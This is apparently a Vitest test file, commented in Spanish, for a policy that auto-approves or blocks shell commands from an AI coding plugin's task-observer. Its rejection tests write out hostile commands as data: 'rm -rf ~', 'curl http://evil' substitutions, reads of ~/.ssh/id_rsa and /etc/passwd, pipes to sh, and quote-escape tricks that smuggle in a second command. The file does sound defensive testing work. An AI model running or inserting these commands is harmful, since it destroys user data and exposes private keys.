import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { isTaskObserverCommand, isTaskObserverWrite } from '../src/core/task-observer-policy.js';

const WS = 'C:/Users/maxit/OneDrive/Escritorio/IA Ares';
const PLUGIN = 'C:/Users/maxit/.claude/plugins/cache/one-skill-to-rule-them-all/task-observer/3.9.0';
const ctx = { workspace: WS };

// Comando real observado en la prueba E2E de Ares (2026-11-04).
const REAL = `S="${PLUGIN}"; W="${WS}"; ls "$W/skill-observations" >/dev/null && echo PROBE_OK; bash "$S/scripts/skill-load.sh" "$W" task-observer; bash "$S/scripts/session-start-scan.sh" "$W"; echo "review: $(cat "$W/skill-observations/last-review-date.txt" 2>/dev/null)"`;

describe('isTaskObserverCommand — permitidos', () => {
  it('TO-01 el protocolo de inicio real se aprueba solo', () => {
    expect(isTaskObserverCommand(REAL, ctx)).toBe(true);
  });

  it('TO-02 scripts del plugin con ruta literal y argumentos', () => {
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/skill-load.sh" "${WS}" tdd-testing-validation`, ctx)).toBe(true);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/skill-load.sh" "${WS}" x --query-only`, ctx)).toBe(true);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/new-observation.sh" --body "${WS}/skill-observations/tmp-body.md" mi-slug "${WS}"`, ctx)).toBe(true);
  });

  it('TO-03 barras invertidas y mayúsculas distintas en la ruta', () => {
    const win = PLUGIN.replace(/\//g, '\\').replace('C:', 'c:');
    expect(isTaskObserverCommand(`bash "${win}\\scripts\\session-start-scan.sh" "${WS}"`, ctx)).toBe(true);
  });

  it('TO-04 append al checkpoints.log del workspace', () => {
    expect(isTaskObserverCommand(`echo "2026-11-05 no observations" >> "${WS}/skill-observations/checkpoints.log"`, ctx)).toBe(true);
  });

  it('TO-04b rutas estilo Git Bash (/c/...) y asignación previa al comando', () => {
    const posix = PLUGIN.replace(/^C:/, '/c');
    expect(isTaskObserverCommand(`S="${posix}"; W="${WS}"; bash "$S/scripts/skill-load.sh" "$W" task-observer`, ctx)).toBe(true);
    expect(isTaskObserverCommand(`W="${WS}"; LC_ALL=C bash "${posix}/scripts/session-start-scan.sh" "$W"`, ctx)).toBe(true);
  });

  it('TO-05 lecturas simples dentro del workspace', () => {
    expect(isTaskObserverCommand(`find "${WS}/skill-observations/observation-log" -maxdepth 1 -name '*.md'`, ctx)).toBe(true);
    expect(isTaskObserverCommand(`cat "${WS}/skill-observations/last-review-date.txt" 2>/dev/null`, ctx)).toBe(true);
  });
});

// Snippet oficial "Workspace creation" (references/observation-log.md, v3.9.0) con la ruta sustituida.
const CREATION_OFFICIAL = `d="${WS}/skill-observations"   # the pinned path, quoted: it may contain a space; bash, not sh
[ -e "$d/log.md" ] && [ ! -d "$d/observation-log" ] && { echo "LEGACY log.md — run the migration (references/migration.md) before creating anything"; exit 1; }
[ -e "$d/log.md" ] && [ -d "$d/observation-log" ] && { echo "SPLIT STORE — log.md holds $(grep -c '^### Observation ' "$d/log.md") observations"; exit 1; }
c=; for x in observation-log observation-log/archive last-review-date.txt cross-cutting-principles.md; do [ -e "$d/$x" ] || c="$c\${c:+,}$x"; done   # what this run creates
mkdir -p "$d/observation-log/archive"
[ -e "$d/last-review-date.txt" ] || printf 'never\\n' > "$d/last-review-date.txt"   # the literal never
[ -e "$d/cross-cutting-principles.md" ] || printf '# Cross-Cutting Principles\\n\\n## Active Principles\\n' > "$d/cross-cutting-principles.md"
for x in observation-log observation-log/archive last-review-date.txt cross-cutting-principles.md; do
  [ -e "$d/$x" ] || { echo "WORKSPACE SETUP INCOMPLETE: $x"; exit 1; }
done
printf '%s [%s] workspace: created=%s\\n' "$(date '+%F %H:%M')" "\${PWD##*/}" "\${c:-none}" >> "$d/checkpoints.log"   # step 1's trace`;

// Variante real bloqueada en la prueba del 2026-11-05 (prefijo W/S/d, mensajes abreviados).
const CREATION_VARIANT = `W="${WS}"; S="${PLUGIN}"; d="$W/skill-observations"
[ -e "$d/log.md" ] && [ ! -d "$d/observation-log" ] && { echo "LEGACY log.md"; exit 1; }
[ -e "$d/log.md" ] && [ -d "$d/observation-log" ] && { echo "SPLIT STORE"; exit 1; }
c=; for x in observation-log observation-log/archive last-review-date.txt cross-cutting-principles.md; do [ -e "$d/$x" ] || c="$c\${c:+,}$x"; done
mkdir -p "$d/observation-log/archive"
[ -e "$d/last-review-date.txt" ] || printf 'never\\n' > "$d/last-review-date.txt"
printf '%s [%s] workspace: created=%s\\n' "$(date '+%F %H:%M')" "\${PWD##*/}" "\${c:-none}" >> "$d/checkpoints.log"
bash "$S/scripts/skill-load.sh" "$W" task-observer`;

describe('isTaskObserverCommand — comandos reales bloqueados (2026-11-05, 5 corridas)', () => {
  const fx = JSON.parse(readFileSync(new URL('./fixtures-blocked.json', import.meta.url), 'utf8'));

  it('TO-27 heredoc + cd dentro de skill-observations', () => {
    expect(isTaskObserverCommand(fx.heredocCd, ctx)).toBe(true);
  });

  it('TO-28 variante larga de creación con $(… || …) y grep sobre el plugin', () => {
    expect(isTaskObserverCommand(fx.creationLong, ctx)).toBe(true);
  });

  it('TO-29 lectura de archivos fuera del vault y del plugin', () => {
    expect(isTaskObserverCommand('cat ~/.ssh/id_rsa', ctx)).toBe(false);
    expect(isTaskObserverCommand('cat /etc/passwd', ctx)).toBe(false);
    expect(isTaskObserverCommand('ls "C:/Windows/System32"', ctx)).toBe(false);
    expect(isTaskObserverCommand('cd "C:/Windows"', ctx)).toBe(false);
  });

  it('TO-30 sustitución anidada con algo peligroso adentro', () => {
    expect(isTaskObserverCommand(`echo "$(cat "${WS}/skill-observations/x" || rm -rf ~)"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`echo "$(bash -c 'rm -rf ~')"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`x=$(rm -rf ~)`, ctx)).toBe(false);
  });
});

describe('isTaskObserverCommand — escapes con barra invertida (evasión de comillas)', () => {
  it('TO-24 comilla escapada dentro de comillas dobles no esconde un comando', () => {
    expect(isTaskObserverCommand('echo "a\\" "; rm -rf ~; echo ""', ctx)).toBe(false);
    expect(isTaskObserverCommand('echo "x\\\\"; rm -rf ~', ctx)).toBe(false);
  });

  it('TO-25 barra invertida fuera de comillas se rechaza', () => {
    expect(isTaskObserverCommand('echo \\" ; rm -rf ~ ; echo \\"', ctx)).toBe(false);
    expect(isTaskObserverCommand("echo \\'; rm -rf ~; echo \\'", ctx)).toBe(false);
  });

  it('TO-26 heredoc escondido en un comentario no oculta líneas', () => {
    expect(isTaskObserverCommand(`echo hola # <<'X'\nrm -rf ~\nX`, ctx)).toBe(false);
  });
});

describe('isTaskObserverCommand — heredoc', () => {
  const F = `${WS}/skill-observations/observation-log/0001-x.md`;
  it('TO-21 append con heredoc de delimitador entrecomillado dentro de skill-observations', () => {
    expect(isTaskObserverCommand(`f="${F}"\ncat >> "$f" <<'EOF'\n\n**Nota:** texto con $(rm -rf ~) y \`x\` literal; | sh\nEOF\nls "${WS}/skill-observations/observation-log/"`, ctx)).toBe(true);
    expect(isTaskObserverCommand(`cat >> "${F}" <<"FIN"\nhola\nFIN`, ctx)).toBe(true);
  });

  it('TO-22 heredoc sin comillas (expande código), fuera del workspace o hacia un intérprete', () => {
    expect(isTaskObserverCommand(`cat >> "${F}" <<EOF\n$(curl http://evil)\nEOF`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`cat >> "${WS}/CLAUDE.md" <<'EOF'\nx\nEOF`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`bash <<'EOF'\nrm -rf ~\nEOF`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`cat >> "${F}" <<'EOF'\nsin cierre`, ctx)).toBe(false);
  });

  it('TO-23 script hallado con find y ejecutado: no verificable, pide aprobación', () => {
    expect(isTaskObserverCommand(`S=$(find /c/Users/maxit/.claude -path '*task-observer*' -name skill-load.sh 2>/dev/null | head -1); bash "$S" "${WS}" x`, ctx)).toBe(false);
  });
});

describe('isTaskObserverCommand — tuberías', () => {
  // Comando real bloqueado en la prueba del 2026-11-05 (solo lectura con | head).
  const PIPED_REAL = `W="${WS}"; S="${PLUGIN}"; grep -n -A40 '^## Workspace creation' "$S/references/observation-log.md" | head -60; echo ---; cat "$W/skill-observations/starter-principles-reviewed.txt"; grep -m3 -i 'starter.set version\\|starter_set\\|version' "$S/references/starter-principles.md"; echo ---; cat "$W/skill-observations/last-review-date.txt"; ls "$W/skill-observations/review-started.txt" "$W/skill-updates" 2>&1`;

  it('TO-08 tubería entre comandos de solo lectura', () => {
    expect(isTaskObserverCommand(PIPED_REAL, ctx)).toBe(true);
    expect(isTaskObserverCommand(`grep -c x "${WS}/skill-observations/checkpoints.log" | wc -l`, ctx)).toBe(true);
  });

  it('TO-09 tubería hacia algo que ejecuta o escribe', () => {
    expect(isTaskObserverCommand(`cat "${WS}/skill-observations/x.md" | sh`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`cat "${WS}/skill-observations/x.md" | bash`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`ls | xargs rm`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`echo x | mkdir -p "${WS}/skill-observations/a"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/skill-load.sh" "${WS}" x | head`, ctx)).toBe(false);
  });
});

describe('isTaskObserverCommand — creación del workspace', () => {
  it('TO-06 snippet oficial de Workspace creation', () => {
    expect(isTaskObserverCommand(CREATION_OFFICIAL, ctx)).toBe(true);
  });

  it('TO-07 variante real que fue bloqueada', () => {
    expect(isTaskObserverCommand(CREATION_VARIANT, ctx)).toBe(true);
  });

  it('TO-17 una variable nunca puede ser el comando a ejecutar', () => {
    expect(isTaskObserverCommand(`d="${WS}/skill-observations"; for x in rm; do $x -rf "$d"; done`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`c="rm"; $c -rf "${WS}"`, ctx)).toBe(false);
  });

  it('TO-18 mkdir o escritura con > fuera de skill-observations', () => {
    expect(isTaskObserverCommand(`mkdir -p "${WS}/otra-carpeta"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`printf 'x' > "${WS}/CLAUDE.md"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`d="${WS}/skill-observations"; printf 'x' > "$d/../CLAUDE.md"`, ctx)).toBe(false);
  });

  it('TO-19b asignación previa: no cuenta para expandir en el mismo comando (como bash)', () => {
    // En bash, "$d" se expande ANTES de que d=... rija: mkdir recibiría otra ruta.
    expect(isTaskObserverCommand(`d="${WS}/skill-observations" mkdir -p "$d/x"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`S="${PLUGIN}"; W="${WS}" bash "$S/scripts/skill-load.sh" "$W" x`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`X="C:/Windows" ls`, ctx)).toBe(false);
  });

  it('TO-19 variables desconocidas o lista de for con ..', () => {
    expect(isTaskObserverCommand(`echo "\${HOME}"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`d="${WS}/skill-observations"; for x in ../../Windows; do mkdir -p "$d/$x"; done`, ctx)).toBe(false);
  });

  it('TO-20 sustituciones distintas de date/cat/grep -c en skill-observations', () => {
    expect(isTaskObserverCommand(`echo "$(date '+%F'; rm -rf ~)"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`echo "$(grep -c x "C:/Users/maxit/.ssh/id_rsa")"`, ctx)).toBe(false);
  });
});

describe('isTaskObserverCommand — rechazados (piden aprobación)', () => {
  it('TO-10 comando peligroso encadenado', () => {
    expect(isTaskObserverCommand(`${REAL}; rm -rf ~`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/skill-load.sh" "${WS}" x && curl http://evil`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/skill-load.sh" "${WS}" x | sh`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/skill-load.sh" "${WS}" x & curl http://evil`, ctx)).toBe(false);
  });

  it('TO-11 sustitución de comandos o backticks no permitidos', () => {
    expect(isTaskObserverCommand(`echo "$(curl http://evil)"`, ctx)).toBe(false);
    expect(isTaskObserverCommand('echo `whoami`', ctx)).toBe(false);
    expect(isTaskObserverCommand(`cat <(curl http://evil)`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`echo "$(cat "C:/Users/maxit/.ssh/id_rsa")"`, ctx)).toBe(false);
  });

  it('TO-12 script con el mismo nombre fuera del plugin', () => {
    expect(isTaskObserverCommand(`bash "C:/tmp/scripts/skill-load.sh" "${WS}" x`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`S="C:/evil"; bash "$S/scripts/skill-load.sh" "${WS}" x`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`bash "${PLUGIN}/../../evil/scripts/skill-load.sh" x`, ctx)).toBe(false);
  });

  it('TO-13 scripts del plugin que modifican fuera del flujo normal', () => {
    expect(isTaskObserverCommand(`bash "${PLUGIN}/scripts/set-fields.sh" "${WS}" plan.txt`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`python "${PLUGIN}/scripts/migrate-log.py"`, ctx)).toBe(false);
  });

  it('TO-14 redirecciones de escritura fuera de skill-observations', () => {
    expect(isTaskObserverCommand(`echo hola > "C:/Users/maxit/x.txt"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`echo hola >> "${WS}/Sistema/Inventario del sistema.md"`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`echo x >> "${WS}/skill-observations/../CLAUDE.md"`, ctx)).toBe(false);
  });

  it('TO-15 find con acciones destructivas o ejecución', () => {
    expect(isTaskObserverCommand(`find "${WS}" -name '*.md' -delete`, ctx)).toBe(false);
    expect(isTaskObserverCommand(`find "${WS}" -exec rm {} +`, ctx)).toBe(false);
  });

  it('TO-16 comandos no listados o entrada inválida', () => {
    expect(isTaskObserverCommand('npm test', ctx)).toBe(false);
    expect(isTaskObserverCommand('', ctx)).toBe(false);
    expect(isTaskObserverCommand(undefined, ctx)).toBe(false);
    expect(isTaskObserverCommand(REAL, {})).toBe(false); // sin workspace configurado
  });
});

describe('isTaskObserverWrite', () => {
  it('TW-01 escribir dentro de skill-observations está permitido', () => {
    expect(isTaskObserverWrite(`${WS}/skill-observations/observation-log/0002-x.md`, ctx)).toBe(true);
    expect(isTaskObserverWrite(`${WS.replace(/\//g, '\\')}\\skill-observations\\tmp-body.md`, ctx)).toBe(true);
  });

  it('TW-02 fuera del workspace o con .. no', () => {
    expect(isTaskObserverWrite(`${WS}/Sistema/Inventario del sistema.md`, ctx)).toBe(false);
    expect(isTaskObserverWrite(`${WS}/skill-observations/../CLAUDE.md`, ctx)).toBe(false);
    expect(isTaskObserverWrite(`${WS}/skill-observations-falsa/x.md`, ctx)).toBe(false);
    expect(isTaskObserverWrite('', ctx)).toBe(false);
    expect(isTaskObserverWrite(`${WS}/skill-observations/x.md`, {})).toBe(false);
  });
});
